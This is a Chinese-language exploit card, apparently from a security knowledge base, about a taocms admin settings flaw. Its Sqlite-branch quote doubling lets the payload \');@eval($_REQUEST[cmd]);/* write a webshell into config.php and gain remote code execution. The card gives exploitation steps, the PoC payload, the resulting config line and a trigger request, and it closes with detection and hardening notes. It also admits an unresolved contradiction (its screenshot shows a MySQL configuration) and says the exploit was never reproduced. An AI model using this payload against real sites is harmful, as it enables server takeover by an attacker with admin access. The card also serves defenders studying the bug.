---
id: web-php-taocms-config-write-safeword-quote-escape-getshell
title: taocms 网站设置写 config.php：Sqlite 分支把单引号替换为两个单引号，\\' 逃逸字符串注入 eval 致 RCE
type: scenario
domain: web
path: web/php/rce
technique: taocms-config-write-quote-doubling-escape
aliases:
- taocms 网站设置 getshell
- config.php 写入
- safeword 绕过
- 单引号替换两个单引号
- \');@eval
tags:
- php
- taocms
- config-write
- quote-escape
- sqlite
- webshell
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V779
  verified_at: '2026-11-14T19:36:20+08:00'
  notes: 已对照 Config::update、safeword 分支与 config.php 截图核对；payload 结尾按原图由 // 修正为 /*；原文 config 截图显示 DB=Mysql 与“需 Sqlite”前提存在矛盾，已在卡内边界注明。未验证点：未实际复现；外链图缺失；无 sources/source_url。
---

## 一句话结论

taocms 后台「网站设置」把提交的表单字段拼成 `define('KEY','VALUE');` 写入 `config.php`；当数据库为 Sqlite 时 `safeword()` 采用「单引号替换为两个单引号」的转义方式，攻击者提交 `\');@eval($_REQUEST[cmd]);/*`，双写后第一个单引号被反斜杠转义、第二个单引号闭合字符串，后续 `eval` 逃逸到 PHP 代码中，config.php 被任意页面 include 即 RCE。

## 原理

- **写入点**：`include/Model/Config.php` 的 `update()` 遍历 `$_POST` 字段，`$configData .= 'define("'.$key.'","'.Base::safeword($configs).'");'`（原文截图的实际生成结果使用单引号形式 `define('KEY','VALUE');`），最后 `file_put_contents(SYS_ROOT.'config.php', $configData)`；写入前只检查 config.php 可写。
- **过滤分支**：`Base::safeword($text, $level=8)` 的 default 分支判断 `ucfirst(DB)=='Sqlite'`：成立时执行 `str_replace("'", "''", $text)`（把单引号替换为两个单引号）；否则走 `addslashes()`。
- **为什么双写单引号仍可逃逸**：生成代码为 `define('WEBINFO','<payload>');`。payload `\');@eval($_REQUEST[cmd]);/*` 经替换后变为 `\'');@eval($_REQUEST[cmd]);/*`：
  - 字符串开头的 `\` 先转义第一个 `'`（`\'` 在单引号字符串中表示字面单引号，不结束字符串）；
  - 紧跟的第二个 `'` 没有被转义，正常闭合字符串；
  - 随后的 `);@eval($_REQUEST[cmd]);/*` 变成 PHP 语句执行，`/*` 注释掉模板剩余的引号和分号（原文截图 config.php 中注入行结尾即为 `/*`）。
  - 若走 `addslashes`（MySQL 分支），`\` 与 `'` 都会被转义，该 payload 失效——所以利用前提是 Sqlite。
- **触发面**：config.php 被 `api.php`、`admin.php`、`wap/index.php` 等大量入口 include，写入后请求任意入口即可执行 eval。
- **为什么成立**：转义的目标是“让单引号在单引号字符串里安全”，但把一个转义字符（反斜杠）与两个引号组合时只处理了引号数量、没有处理“反斜杠+引号”的转义语义，导致可构造出 `\'` + 闭合引号的序列。

## 触发条件

- 已登录后台管理员会话，能访问「网站设置」提交表单。
- 站点数据库类型为 Sqlite（`DB` 配置为 Sqlite），从而走单引号双写分支。
- `SYS_ROOT.config.php` 对 Web 进程可写（安装后默认通常可写）。
- 任意页面会 include config.php（正常 CMS 都满足）。

## 利用步骤

1. 登录后台，打开「网站设置」，确认表单字段会写入 config.php（修改后 config.php 内容变化）。
2. 在「网站简介」等文本字段填入 payload：`\');@eval($_REQUEST[cmd]);/*`。
3. 提交保存，观察 config.php 中出现注入的 `eval` 语句。
4. 访问任意入口（如 `index.php?cmd=phpinfo();` 或 `wap/index.php`）传入 `cmd` 参数执行 PHP 代码。
5. 清理：恢复原配置内容、删除 webshell 痕迹。

## PoC

payload：

```text
\');@eval($_REQUEST[cmd]);/*
```

生成的 config.php 片段（原文截图）：

```php
define('WEBINFO', '\'');@eval($_REQUEST[cmd]);/*');
```

触发：

```http
GET /index.php?cmd=phpinfo(); HTTP/1.1
Host: www.taocms6.com
```

## 变体与关联

- **变体**：其他把用户输入拼进 PHP 配置文件、并用“单引号双写/反斜杠转义”处理的 CMS，可尝试同类的 `\'`/`\\'` 组合逃逸；若生成代码用双引号包裹值，需改用双引号上下文 payload。
- **变体**：若能写 `.htaccess`/`config.inc.php` 等被 include 的文件，也可直接写 webshell。
- **关联**：[[web-php-taocms-category-cache-array-include-getshell]]（同系统栏目缓存 include getshell）、[[web-php-rce-install-config-unescaped-dbname]]（安装向导写 config 的同类链）、[[web-php-rce-empirebak-backup-tablename-config-injection]]（同类把参数注入配置文件）。
- **边界**：MySQL 分支使用 addslashes 时该 payload 不成立；config.php 不可写、后台非 Sqlite 或过滤改为参数化/白名单时失效。注：原文环境截图（config.php 第 15 行）显示 `define('DB','Mysql')`，与文中“需 Sqlite”的前提矛盾；该 payload 只有在单引号双写分支才成立，复现时需确认实际生效的是该分支（原文未解释此矛盾）。

## 检测与防御

- **防御**：配置写入用 `var_export()`/`json_encode` 而不是手工拼接；对值使用正确的 PHP 字符串转义（`addslashes`/`mysqli_real_escape_string` 或直接写数组配置），不要用单引号双写这种“SQL 式”转义处理 PHP 代码。
- **加固**：config.php 移出 Web 根或设为只读；后台配置修改二次确认与审计；限制后台账号权限。
- **检测**：config.php 内容出现 `eval`、`assert`、`$_REQUEST`、`$_POST` 等危险函数；config.php 修改时间与后台设置操作对应；请求参数含 `\');`、`@eval`、`/*` 等特征。
